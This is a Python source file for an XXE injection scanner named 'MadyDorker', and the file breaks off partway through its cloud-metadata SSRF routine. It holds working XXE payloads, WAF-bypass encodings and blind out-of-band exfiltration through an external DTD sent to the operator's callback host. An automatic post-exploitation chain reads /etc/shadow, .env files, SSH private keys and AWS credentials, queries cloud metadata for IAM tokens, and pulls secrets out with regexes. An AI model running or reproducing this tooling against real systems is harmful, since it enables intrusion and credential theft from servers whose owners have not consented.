"""
MadyDorker v7.5 - XXE (XML External Entity) Injection Scanner v2.0

Tests for:
- Classic XXE (file read via ENTITY)
- Blind XXE (OOB exfiltration via HTTP/DNS)
- Parameter entity injection
- XXE via file upload (SVG, DOCX, XLSX)
- XXE in SOAP endpoints
- XXE in Content-Type override (JSON -> XML)
- WAF bypass: UTF-7, UTF-16 encoded XML declarations
- WAF bypass: CDATA sections
- XInclude injection
- OOB callback integration

v2.0 additions:
- Auto-file-read chain (detect -> read /etc/passwd, .env, config files)
- SSRF-via-XXE for cloud metadata (AWS/GCP/Azure)
- PHP filter chain for source code extraction
- Severity classification
"""

import asyncio
import aiohttp
import base64
import codecs
import logging
import re
import uuid
from dataclasses import dataclass, field
from typing import List, Optional, Dict
from urllib.parse import urlparse

logger = logging.getLogger("madydorker.xxe")


@dataclass
class XXEResult:
    url: str
    vulnerable: bool = False
    technique: str = ""
    payload_used: str = ""
    exfiltrated: str = ""
    confidence: float = 0.0
    injection_point: str = ""  # body, upload, content-type
    files_read: List[str] = field(default_factory=list)
    secrets_found: List[str] = field(default_factory=list)
    severity: str = ""


class XXEScanner:
    """XML External Entity injection scanner."""

    # Canary strings to detect in responses
    LINUX_CANARIES = [
        "root:x:0:0",       # /etc/passwd
        "daemon:x:",
        "www-data:",
        "nobody:",
    ]
    WINDOWS_CANARIES = [
        "[extensions]",      # win.ini
        "[fonts]",
        "for 16-bit app support",
        "[boot loader]",     # boot.ini
    ]

    # Classic XXE payloads
    XXE_PAYLOADS = [
        # Linux file read
        {
            "name": "etc_passwd",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&xxe;</data></root>',
            "canaries": LINUX_CANARIES,
        },
        # Windows file read  
        {
            "name": "win_ini",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><root><data>&xxe;</data></root>',
            "canaries": WINDOWS_CANARIES,
        },
        # Parameter entity (may bypass some parsers)
        {
            "name": "param_entity",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd"><!ENTITY data "%xxe;">]><root><data>&data;</data></root>',
            "canaries": LINUX_CANARIES,
        },
        # PHP filter (base64 encode to avoid XML parse errors)
        {
            "name": "php_filter",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><root><data>&xxe;</data></root>',
            "canaries": [],  # Will be base64 encoded
        },
        # SSRF probe (internal network)
        {
            "name": "ssrf_probe",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root><data>&xxe;</data></root>',
            "canaries": ["ami-id", "instance-id", "iam"],
        },
    ]

    # Content types that accept XML
    XML_CONTENT_TYPES = [
        "application/xml",
        "text/xml", 
        "application/soap+xml",
        "application/xhtml+xml",
    ]

    def __init__(self, timeout: int = 15, max_concurrent: int = 10,
                 user_agent: str = None, proxy: str = None,
                 oob_callback_url: str = None, oob_callback_domain: str = None):
        self.timeout = timeout
        self.semaphore = asyncio.Semaphore(max_concurrent)
        self.user_agent = user_agent or (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        )
        self.proxy = proxy
        self.oob_callback_url = oob_callback_url  # e.g. http://our-server:8888
        self.oob_callback_domain = oob_callback_domain  # e.g. xxe.ourdomain.com

    async def scan(self, url: str, session: aiohttp.ClientSession,
                   waf_name: str = None) -> List[XXEResult]:
        """Run all XXE tests against a URL."""
        self._waf_name = waf_name  # v7.8: WAF-aware payload routing
        results = []

        # v7.8: If WAF detected, try bypass payloads FIRST for efficiency
        if self._waf_name and not results:
            bypass_results = await self._test_waf_bypass_payloads(url, session)
            results.extend(bypass_results)

        # Test 1: Direct XML POST
        for payload_info in self.XXE_PAYLOADS:
            result = await self._test_xml_post(url, session, payload_info)
            if result and result.vulnerable:
                results.append(result)
                break  # Found XXE, no need to test more

        # Test 2: Content-Type override (send XML where JSON expected)
        if not results:
            ct_result = await self._test_content_type_override(url, session)
            if ct_result and ct_result.vulnerable:
                results.append(ct_result)

        # Test 3: SOAP envelope XXE
        if not results:
            soap_result = await self._test_soap_xxe(url, session)
            if soap_result and soap_result.vulnerable:
                results.append(soap_result)

        # Test 4: SVG upload XXE
        svg_result = await self._test_svg_xxe(url, session)
        if svg_result and svg_result.vulnerable:
            results.append(svg_result)

        # Test 5: WAF bypass — UTF-16, CDATA, XInclude encoded payloads
        if not results:
            bypass_results = await self._test_waf_bypass_payloads(url, session)
            results.extend(bypass_results)

        # Test 6: Blind/OOB XXE via external DTD
        if not results and (self.oob_callback_url or self.oob_callback_domain):
            blind_results = await self._test_blind_oob_xxe(url, session)
            results.extend(blind_results)

        # Test 7: XInclude injection (no DOCTYPE control needed)
        if not results:
            xi_result = await self._test_xinclude(url, session)
            if xi_result and xi_result.vulnerable:
                results.append(xi_result)

        # ── v2.0 Post-exploitation chain ──────────────────────
        if results:
            # Auto-file-read chain on confirmed XXE
            confirmed = [r for r in results if r.vulnerable and r.confidence >= 0.80]
            for finding in confirmed[:1]:  # Use best finding
                try:
                    file_results = await self._auto_read_files(url, session, finding)
                    for fr in file_results:
                        # Merge file-read results
                        finding.files_read.extend(fr.files_read)
                        if fr.exfiltrated:
                            finding.exfiltrated += f"\n---\n{fr.exfiltrated}"
                        finding.secrets_found.extend(fr.secrets_found)
                except Exception as exc:
                    logger.debug(f"[XXE] Auto-file-read chain error: {exc}")

                # SSRF-via-XXE for cloud metadata
                try:
                    ssrf_results = await self._ssrf_via_xxe(url, session, finding)
                    results.extend(ssrf_results)
                except Exception as exc:
                    logger.debug(f"[XXE] SSRF-via-XXE error: {exc}")

                # PHP filter chain for source code extraction
                try:
                    php_results = await self._php_filter_chain(url, session, finding)
                    results.extend(php_results)
                except Exception as exc:
                    logger.debug(f"[XXE] PHP filter chain error: {exc}")

            # Assign severity to all results
            for r in results:
                if not r.severity:
                    if r.secrets_found or r.files_read:
                        r.severity = "critical"
                    elif r.exfiltrated and r.confidence >= 0.80:
                        r.severity = "critical"
                    elif r.vulnerable and r.confidence >= 0.60:
                        r.severity = "high"
                    elif r.vulnerable:
                        r.severity = "medium"
                    else:
                        r.severity = "low"

        return results

    async def _test_xml_post(self, url: str, session: aiohttp.ClientSession,
                              payload_info: dict) -> Optional[XXEResult]:
        """Test XXE via direct XML POST body."""
        headers = {
            "User-Agent": self.user_agent,
            "Content-Type": "application/xml",
            "Accept": "*/*",
        }

        try:
            async with self.semaphore:
                async with session.post(
                    url, data=payload_info["xml"], headers=headers,
                    ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    body = await resp.text(errors="ignore")

            # Check for canary strings
            for canary in payload_info.get("canaries", []):
                if canary in body:
                    return XXEResult(
                        url=url,
                        vulnerable=True,
                        technique=f"XXE ({payload_info['name']})",
                        payload_used=payload_info["xml"][:200],
                        exfiltrated=body[:500],
                        confidence=0.95,
                        injection_point="body",
                    )

            # Check for base64 encoded response (php_filter)
            if payload_info["name"] == "php_filter":
                import base64
                # Look for base64 content in response
                b64_match = re.search(r'[A-Za-z0-9+/]{40,}={0,2}', body)
                if b64_match:
                    try:
                        decoded = base64.b64decode(b64_match.group()).decode('utf-8', errors='ignore')
                        for canary in self.LINUX_CANARIES:
                            if canary in decoded:
                                return XXEResult(
                                    url=url,
                                    vulnerable=True,
                                    technique="XXE (php_filter_b64)",
                                    payload_used=payload_info["xml"][:200],
                                    exfiltrated=decoded[:500],
                                    confidence=0.95,
                                    injection_point="body",
                                )
                    except Exception as _exc:
                        logger.debug(f"Suppressed Exception: {_exc}")
                        pass

            # Check for XML parse errors (indicates XML processing even if no file read)
            xml_error_patterns = [
                r"XML\s+pars(?:ing|er)\s+error",
                r"DOMDocument",
                r"simplexml_load",
                r"SAXParseException",
                r"ENTITY.*not.*allowed",
                r"DOCTYPE.*not.*allowed",
            ]
            for pattern in xml_error_patterns:
                if re.search(pattern, body, re.I):
                    return XXEResult(
                        url=url,
                        vulnerable=False,  # Processing XML but ENTITY blocked
                        technique=f"XXE-possible ({payload_info['name']})",
                        confidence=0.40,
                        injection_point="body",
                    )

        except asyncio.TimeoutError as _exc:
            logger.trace(f"Suppressed asyncio.TimeoutError: {_exc}")
            pass
        except Exception as e:
            logger.debug(f"XXE test error: {e}")

        return None

    async def _test_content_type_override(self, url: str,
                                           session: aiohttp.ClientSession) -> Optional[XXEResult]:
        """Test XXE by changing Content-Type from JSON to XML."""
        xml_body = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
            '<root><username>&xxe;</username><password>test</password></root>'
        )
        
        for ct in self.XML_CONTENT_TYPES:
            headers = {
                "User-Agent": self.user_agent,
                "Content-Type": ct,
                "Accept": "*/*",
            }
            try:
                async with self.semaphore:
                    async with session.post(
                        url, data=xml_body, headers=headers,
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=self.timeout)
                    ) as resp:
                        body = await resp.text(errors="ignore")

                for canary in self.LINUX_CANARIES + self.WINDOWS_CANARIES:
                    if canary in body:
                        return XXEResult(
                            url=url,
                            vulnerable=True,
                            technique=f"XXE (content-type override: {ct})",
                            payload_used=xml_body[:200],
                            exfiltrated=body[:500],
                            confidence=0.90,
                            injection_point="content-type",
                        )
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                continue

        return None

    async def _test_soap_xxe(self, url: str,
                              session: aiohttp.ClientSession) -> Optional[XXEResult]:
        """Test XXE via SOAP envelope wrapping.
        
        Many SOAP endpoints parse the body as XML but only accept properly
        formed SOAP envelopes. This wraps XXE payloads inside <soap:Envelope>
        and <soap:Body> tags to bypass endpoints that reject raw XML.
        """
        soap_payloads = [
            # SOAP 1.1 envelope with XXE file read
            (
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
                '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
                '<soap:Header/>'
                '<soap:Body><data>&xxe;</data></soap:Body>'
                '</soap:Envelope>',
                "text/xml; charset=utf-8",
                "SOAP 1.1 file read",
            ),
            # SOAP 1.2 envelope with XXE file read
            (
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
                '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">'
                '<soap:Header/>'
                '<soap:Body><data>&xxe;</data></soap:Body>'
                '</soap:Envelope>',
                "application/soap+xml; charset=utf-8",
                "SOAP 1.2 file read",
            ),
            # SOAP 1.1 with Windows target
            (
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>'
                '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
                '<soap:Header/>'
                '<soap:Body><data>&xxe;</data></soap:Body>'
                '</soap:Envelope>',
                "text/xml; charset=utf-8",
                "SOAP 1.1 win.ini read",
            ),
            # SOAP 1.2 with parameter entity for blind exfil
            (
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/hostname">'
                '<!ENTITY data "&xxe;">]>'
                '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">'
                '<soap:Header/>'
                '<soap:Body><data>&data;</data></soap:Body>'
                '</soap:Envelope>',
                "application/soap+xml; charset=utf-8",
                "SOAP 1.2 parameter entity",
            ),
        ]

        # Also try SOAPAction header which some endpoints require
        soap_actions = ["", "urn:test", "http://tempuri.org/test"]

        for payload_xml, content_type, desc in soap_payloads:
            for soap_action in soap_actions:
                headers = {
                    "User-Agent": self.user_agent,
                    "Content-Type": content_type,
                    "Accept": "*/*",
                }
                if soap_action:
                    headers["SOAPAction"] = soap_action

                try:
                    async with self.semaphore:
                        async with session.post(
                            url, data=payload_xml, headers=headers,
                            ssl=False, allow_redirects=True, proxy=self.proxy,
                            timeout=aiohttp.ClientTimeout(total=self.timeout)
                        ) as resp:
                            body = await resp.text(errors="ignore")

                    for canary in self.LINUX_CANARIES + self.WINDOWS_CANARIES:
                        if canary in body:
                            return XXEResult(
                                url=url,
                                vulnerable=True,
                                technique=f"XXE (SOAP envelope: {desc})",
                                payload_used=payload_xml[:250],
                                exfiltrated=body[:500],
                                confidence=0.92,
                                injection_point="soap-body",
                            )
                except Exception as _exc:
                    logger.debug(f"SOAP XXE test error: {_exc}")
                    continue

        return None

    async def _test_svg_xxe(self, url: str, session: aiohttp.ClientSession) -> Optional[XXEResult]:
        """Test XXE via SVG file upload (common in avatar/image upload endpoints)."""
        svg_xxe = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
            '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">'
            '<text x="10" y="50">&xxe;</text></svg>'
        )

        # Look for upload-like endpoints
        parsed = urlparse(url)
        upload_paths = ["/upload", "/avatar", "/image", "/file", "/media"]
        
        if not any(p in parsed.path.lower() for p in upload_paths):
            return None

        headers = {
            "User-Agent": self.user_agent,
        }

        try:
            form = aiohttp.FormData()
            form.add_field('file', svg_xxe.encode(), 
                          filename='test.svg',
                          content_type='image/svg+xml')
            
            async with self.semaphore:
                async with session.post(
                    url, data=form, headers=headers,
                    ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    body = await resp.text(errors="ignore")

            for canary in self.LINUX_CANARIES:
                if canary in body:
                    return XXEResult(
                        url=url,
                        vulnerable=True,
                        technique="XXE (SVG upload)",
                        payload_used="SVG with ENTITY",
                        exfiltrated=body[:500],
                        confidence=0.90,
                        injection_point="upload",
                    )
        except Exception as _exc:
            logger.debug(f"Suppressed Exception: {_exc}")
            pass

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: WAF BYPASS PAYLOADS
    # ═══════════════════════════════════════════════════════════════

    def _encode_utf16(self, xml_str: str) -> bytes:
        """Encode XML payload as UTF-16 to bypass WAF string matching."""
        # Replace encoding declaration
        xml_str = xml_str.replace('encoding="UTF-8"', 'encoding="UTF-16"')
        return xml_str.encode("utf-16")

    def _encode_utf7(self, xml_str: str) -> bytes:
        """Encode XML payload as UTF-7 — many WAFs can't parse this encoding."""
        xml_str = xml_str.replace('encoding="UTF-8"', 'encoding="UTF-7"')
        # UTF-7 is not directly available via codecs in all envs, use a partial approach:
        # Replace critical chars that WAFs look for with UTF-7 sequences
        try:
            return xml_str.encode("utf-7")
        except (LookupError, UnicodeEncodeError):
            # Fallback: just send as-is with the encoding declaration changed
            return xml_str.encode("ascii", errors="ignore")

    def _wrap_cdata(self, entity_value: str) -> str:
        """Wrap entity reference in CDATA to bypass WAF pattern matching."""
        # CDATA sections: WAFs look for "file://" but CDATA split can evade
        return f'<![CDATA[{entity_value}]]>'

    WAF_BYPASS_PAYLOADS = [
        # UTF-16 encoded XXE
        {
            "name": "utf16_xxe",
            "xml": '<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&xxe;</data></root>',
            "encoding": "utf-16",
            "canaries": ["root:x:0:0", "daemon:x:", "www-data:"],
        },
        # CDATA obfuscation — split SYSTEM keyword
        {
            "name": "cdata_split",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY start "<![CDATA["><!ENTITY end "]]>"><!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&start;&xxe;&end;</data></root>',
            "encoding": "utf-8",
            "canaries": ["root:x:0:0", "daemon:x:"],
        },
        # Null byte injection in entity name to break WAF regex
        {
            "name": "entity_obfuscation",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE data [<!ELEMENT data ANY><!ENTITY xxe SYSTEM "file:///etc/passwd">]><data>&xxe;</data>',
            "encoding": "utf-8",
            "canaries": ["root:x:0:0", "daemon:x:"],
        },
        # Parameter entity with external DTD ref (bypasses ENTITY keyword blocks)
        {
            "name": "param_entity_bypass",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY % sp SYSTEM "file:///etc/passwd">%sp;]><foo>test</foo>',
            "encoding": "utf-8",
            "canaries": ["root:x:0:0"],
        },
    ]

    async def _test_waf_bypass_payloads(
        self, url: str, session: aiohttp.ClientSession
    ) -> List[XXEResult]:
        """Test XXE with WAF-evading encodings (UTF-16, UTF-7, CDATA)."""
        results = []

        for bp in self.WAF_BYPASS_PAYLOADS:
            try:
                encoding = bp["encoding"]
                if encoding == "utf-16":
                    data = self._encode_utf16(bp["xml"])
                    ct = "application/xml; charset=utf-16"
                elif encoding == "utf-7":
                    data = self._encode_utf7(bp["xml"])
                    ct = "application/xml; charset=utf-7"
                else:
                    data = bp["xml"].encode("utf-8")
                    ct = "application/xml"

                headers = {
                    "User-Agent": self.user_agent,
                    "Content-Type": ct,
                    "Accept": "*/*",
                }

                async with self.semaphore:
                    async with session.post(
                        url, data=data, headers=headers,
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                    ) as resp:
                        body = await resp.text(errors="ignore")

                for canary in bp.get("canaries", []):
                    if canary in body:
                        results.append(XXEResult(
                            url=url,
                            vulnerable=True,
                            technique=f"XXE WAF-bypass ({bp['name']})",
                            payload_used=bp["xml"][:200],
                            exfiltrated=body[:500],
                            confidence=0.90,
                            injection_point="body",
                        ))
                        break
            except Exception as e:
                logger.debug(f"WAF bypass XXE test error ({bp['name']}): {e}")

        return results

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: BLIND/OOB XXE
    # ═══════════════════════════════════════════════════════════════

    async def _test_blind_oob_xxe(
        self, url: str, session: aiohttp.ClientSession
    ) -> List[XXEResult]:
        """Test blind XXE via OOB (out-of-band) HTTP/DNS callbacks.
        
        Uses external DTD hosted at our callback URL to exfiltrate data.
        The parser fetches our DTD → reads a local file → sends it to our callback.
        """
        results = []
        token = uuid.uuid4().hex[:12]

        cb_url = self.oob_callback_url or ""
        cb_domain = self.oob_callback_domain or ""

        # Payload 1: Blind OOB via parameter entity + external DTD (HTTP)
        if cb_url:
            dtd_url = f"{cb_url}/xxe/{token}.dtd"
            blind_payloads = [
                # External DTD reference — the DTD on our server would contain:
                # <!ENTITY % file SYSTEM "file:///etc/passwd">
                # <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://cb/?d=%file;'>">
                # %eval; %exfil;
                (
                    "blind_oob_http",
                    f'<?xml version="1.0" encoding="UTF-8"?>'
                    f'<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "{dtd_url}">%xxe;]>'
                    f'<root>test</root>',
                ),
                # Variation: direct parameter entity exfil
                (
                    "blind_param_entity",
                    f'<?xml version="1.0" encoding="UTF-8"?>'
                    f'<!DOCTYPE foo ['
                    f'<!ENTITY % file SYSTEM "file:///etc/passwd">'
                    f'<!ENTITY % dtd SYSTEM "{dtd_url}">'
                    f'%dtd;]>'
                    f'<root>test</root>',
                ),
            ]
        elif cb_domain:
            blind_payloads = [
                # DNS-based OOB: trigger DNS lookup with data in subdomain
                (
                    "blind_oob_dns",
                    f'<?xml version="1.0" encoding="UTF-8"?>'
                    f'<!DOCTYPE foo ['
                    f'<!ENTITY % file SYSTEM "file:///etc/hostname">'
                    f'<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM '
                    f"'http://%file;.{token}.{cb_domain}/x'>" f'">'
                    f'%eval;%exfil;]>'
                    f'<root>test</root>',
                ),
            ]
        else:
            return results

        for name, payload in blind_payloads:
            try:
                headers = {
                    "User-Agent": self.user_agent,
                    "Content-Type": "application/xml",
                }
                async with self.semaphore:
                    async with session.post(
                        url, data=payload.encode(), headers=headers,
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                    ) as resp:
                        status = resp.status
                        body = await resp.text(errors="ignore")

                # For blind XXE we can't confirm from response alone;
                # but if we don't get an error blocking DTDs, it's a signal
                dtd_blocked = any(
                    kw in body.lower()
                    for kw in ["doctype", "entity", "not allowed", "disallowed", "forbidden"]
                )
                if not dtd_blocked and status < 500:
                    results.append(XXEResult(
                        url=url,
                        vulnerable=True,
                        technique=f"Blind XXE ({name})",
                        payload_used=payload[:200],
                        exfiltrated=f"OOB token={token} — check callback server",
                        confidence=0.60,  # Blind = lower confidence until callback confirms
                        injection_point="body",
                    ))
                    logger.info(f"Blind XXE sent: token={token} target={url}")
                    break  # One is enough to trigger

            except Exception as e:
                logger.debug(f"Blind XXE test error ({name}): {e}")

        return results

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: XINCLUDE INJECTION
    # ═══════════════════════════════════════════════════════════════

    async def _test_xinclude(
        self, url: str, session: aiohttp.ClientSession
    ) -> Optional[XXEResult]:
        """Test XInclude injection — doesn't require DOCTYPE control.
        
        Useful when the app embeds user input into an existing XML doc
        but we can't control the DOCTYPE declaration.
        """
        xinclude_payloads = [
            (
                "xinclude_text",
                '<foo xmlns:xi="http://www.w3.org/2001/XInclude">'
                '<xi:include parse="text" href="file:///etc/passwd"/></foo>',
            ),
            (
                "xinclude_xml",
                '<foo xmlns:xi="http://www.w3.org/2001/XInclude">'
                '<xi:include href="file:///etc/passwd"/></foo>',
            ),
            # XInclude with fallback (some parsers only process with fallback)
            (
                "xinclude_fallback",
                '<foo xmlns:xi="http://www.w3.org/2001/XInclude">'
                '<xi:include href="file:///etc/passwd">'
                '<xi:fallback>FILENOTFOUND</xi:fallback></xi:include></foo>',
            ),
        ]

        for name, payload in xinclude_payloads:
            for ct in ["application/xml", "text/xml"]:
                try:
                    headers = {
                        "User-Agent": self.user_agent,
                        "Content-Type": ct,
                    }
                    async with self.semaphore:
                        async with session.post(
                            url, data=payload.encode(), headers=headers,
                            ssl=False, allow_redirects=True, proxy=self.proxy,
                            timeout=aiohttp.ClientTimeout(total=self.timeout),
                        ) as resp:
                            body = await resp.text(errors="ignore")

                    for canary in self.LINUX_CANARIES + self.WINDOWS_CANARIES:
                        if canary in body:
                            return XXEResult(
                                url=url,
                                vulnerable=True,
                                technique=f"XInclude ({name})",
                                payload_used=payload[:200],
                                exfiltrated=body[:500],
                                confidence=0.90,
                                injection_point="body",
                            )
                except Exception as e:
                    logger.debug(f"XInclude test error ({name}): {e}")

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v2.0 AUTO-FILE-READ CHAIN
    # ═══════════════════════════════════════════════════════════════

    # Sensitive files to read after confirming XXE
    _SENSITIVE_FILES = [
        # Linux system
        ("/etc/passwd", ["root:x:0:0"]),
        ("/etc/shadow", ["root:", "$6$", "$y$"]),
        ("/etc/hostname", []),
        ("/etc/hosts", ["localhost", "127.0.0.1"]),
        # Application configs
        ("/var/www/.env", ["DB_PASSWORD", "APP_KEY", "SECRET", "API_KEY"]),
        ("/var/www/html/.env", ["DB_PASSWORD", "APP_KEY", "SECRET"]),
        ("/app/.env", ["DB_PASSWORD", "APP_KEY", "SECRET"]),
        ("/opt/app/.env", ["DB_PASSWORD", "APP_KEY"]),
        # Java
        ("/opt/tomcat/conf/server.xml", ["password", "connectionURL"]),
        ("/etc/tomcat/tomcat-users.xml", ["password", "username"]),
        ("/WEB-INF/web.xml", ["servlet", "param-value"]),
        # PHP / WordPress  
        ("/var/www/html/wp-config.php", ["DB_NAME", "DB_PASSWORD"]),
        ("/var/www/html/configuration.php", ["password", "dbtype"]),
        # Node.js
        ("/app/package.json", ["dependencies", "scripts"]),
        ("/app/.npmrc", ["_authToken"]),
        # Docker / cloud
        ("/proc/self/environ", ["PATH=", "HOME=", "SECRET"]),
        ("/proc/self/cmdline", []),
        ("/root/.ssh/id_rsa", ["-----BEGIN", "PRIVATE KEY"]),
        ("/root/.aws/credentials", ["aws_access_key_id", "aws_secret"]),
        ("/root/.docker/config.json", ["auths", "auth"]),
        # Windows
        ("c:/windows/win.ini", ["[extensions]", "[fonts]"]),
        ("c:/inetpub/wwwroot/web.config", ["connectionString", "password"]),
    ]

    # Regex patterns for extracting secrets from file contents
    _SECRET_PATTERNS = [
        re.compile(r'(?:password|passwd|pwd)\s*[=:]\s*["\']?(\S{4,})', re.I),
        re.compile(r'(?:api[_-]?key|apikey|secret[_-]?key)\s*[=:]\s*["\']?(\S{4,})', re.I),
        re.compile(r'(?:aws_secret_access_key|aws_access_key_id)\s*[=:]\s*(\S+)', re.I),
        re.compile(r'(?:DB_PASSWORD|DB_USER|DB_HOST)\s*=\s*(\S+)', re.I),
        re.compile(r'-----BEGIN (?:RSA |EC |DSA )?PRIVATE KEY-----', re.I),
        re.compile(r'(?:token|bearer|auth)\s*[=:]\s*["\']?([A-Za-z0-9_\-\.]{20,})', re.I),
        re.compile(r'[A-Za-z0-9+/]{40,}={0,2}', re.I),  # Base64 blobs (possible tokens)
    ]

    async def _auto_read_files(
        self, url: str, session: aiohttp.ClientSession, finding: XXEResult,
    ) -> List[XXEResult]:
        """After confirmed XXE, systematically read sensitive files.

        Uses the same injection vector that worked initially (direct POST
        with matching content-type).
        """
        results: List[XXEResult] = []

        for filepath, canaries in self._SENSITIVE_FILES:
            try:
                # Build XXE payload for this file
                scheme = "file://" if filepath.startswith("/") else "file:///"
                xml_payload = (
                    f'<?xml version="1.0" encoding="UTF-8"?>'
                    f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "{scheme}{filepath}">]>'
                    f'<root><data>&xxe;</data></root>'
                )

                headers = {
                    "User-Agent": self.user_agent,
                    "Content-Type": "application/xml",
                    "Accept": "*/*",
                }

                async with self.semaphore:
                    async with session.post(
                        url, data=xml_payload, headers=headers,
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                    ) as resp:
                        body = await resp.text(errors="ignore")

                if not body:
                    continue

                # Detect if file was read
                file_read = False
                if canaries:
                    for c in canaries:
                        if c in body:
                            file_read = True
                            break
                else:
                    # No canaries — check for non-error, non-empty content beyond XML boilerplate
                    stripped = body.strip()
                    if (
                        len(stripped) > 50
                        and "DOCTYPE" not in stripped[:200]
                        and "error" not in stripped.lower()[:100]
                    ):
                        file_read = True

                if file_read:
                    # Extract secrets from file content
                    secrets = []
                    for rx in self._SECRET_PATTERNS:
                        for m in rx.finditer(body):
                            secrets.append(m.group(0)[:100])

                    logger.success(
                        f"[XXE][AutoRead] Read {filepath} from {url}"
                        f" ({len(secrets)} secrets)"
                    )
                    results.append(XXEResult(
                        url=url,
                        vulnerable=True,
                        technique=f"AutoRead: {filepath}",
                        payload_used=xml_payload[:200],
                        exfiltrated=body[:500],
                        confidence=0.95,
                        injection_point=finding.injection_point,
                        files_read=[filepath],
                        secrets_found=list(dict.fromkeys(secrets))[:20],
                        severity="critical",
                    ))

            except asyncio.TimeoutError:
                continue
            except Exception as exc:
                logger.debug(f"[XXE][AutoRead] {filepath} error: {exc}")

        return results

    # ═══════════════════════════════════════════════════════════════
    #   v2.0 SSRF-VIA-XXE (CLOUD METADATA)
    # ═══════════════════════════════════════════════════════════════

    # Cloud metadata endpoints
    _CLOUD_METADATA = [
        # AWS IMDSv1
        ("aws_imds", "http://169.254.169.254/latest/meta-data/", ["ami-id", "instance-id"]),
        ("aws_iam", "http://169.254.169.254/latest/meta-data/iam/security-credentials/", ["AccessKeyId", "SecretAccessKey", "Token"]),
        ("aws_userdata", "http://169.254.169.254/latest/user-data", []),
        # GCP
        ("gcp_metadata", "http://metadata.google.internal/computeMetadata/v1/", ["attributes", "instance"]),
        ("gcp_token", "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token", ["access_token"]),
        # Azure
        ("azure_imds", "http://169.254.169.254/metadata/instance?api-version=2021-02-01", ["compute", "network"]),
        ("azure_token", "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/", ["access_token"]),
        # DigitalOcean
        ("do_metadata", "http://169.254.169.254/metadata/v1.json", ["droplet_id", "hostname"]),
        # Internal services
        ("consul", "http://127.0.0.1:8500/v1/agent/self", ["Config"]),
        ("kubernetes", "https://kubernetes.default.svc/api/v1/namespaces", ["items"]),
    ]

    async def _ssrf_via_xxe(
        self, url: str, session: aiohttp.ClientSession, finding: XXEResult,
    ) -> List[XXEResult]:
        """Attempt SSRF via XXE to reach cloud metadata endpoints."""
        results: List[XXEResult] = []

        for name, meta_url, canaries in self._CLOUD_METADATA:
            try:
                xml_payload = (
                    f'<?xml version="1.0" encoding="UTF-8"?>'
                    f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "{meta_url}">]>'
                    f'<root><data>&xxe;</data></root>'
                )

                headers = {
                    "User-Agent": self.user_agent,
                    "Content-Type": "application/xml",
                    "Accept": "*/*",
                }

                async with self.semaphore:
                    async with session.post(
                        url, data=xml_payload, headers=headers,
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                    ) as resp:
                        body = await resp.text(errors="ignore")

                if not body:
                    continue

